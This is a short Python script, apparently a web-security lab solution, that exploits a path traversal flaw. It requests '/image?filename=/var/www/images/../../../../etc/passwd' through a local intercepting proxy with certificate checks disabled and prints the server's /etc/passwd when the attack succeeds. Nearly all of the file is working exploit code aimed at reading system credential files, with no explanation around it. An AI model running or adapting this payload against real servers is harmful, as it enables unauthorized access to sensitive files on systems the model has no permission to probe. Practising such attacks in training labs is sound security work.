import requests
import sys
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def path_traversal(url):
	request_url=url+'/image?filename=/var/www/images/../../../../etc/passwd'
	response=requests.get(request_url,verify=False,proxies=proxies)
	if 'root:x' in response.text:
		print("[+] Success the server is vulnerable to path traversal")
		print("[+] The contents of /etc/passwd is :\n",response.text)
	else:
		print("[-] Failed directory traversal")
		sys.exit(-1)

if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	path_traversal(url)
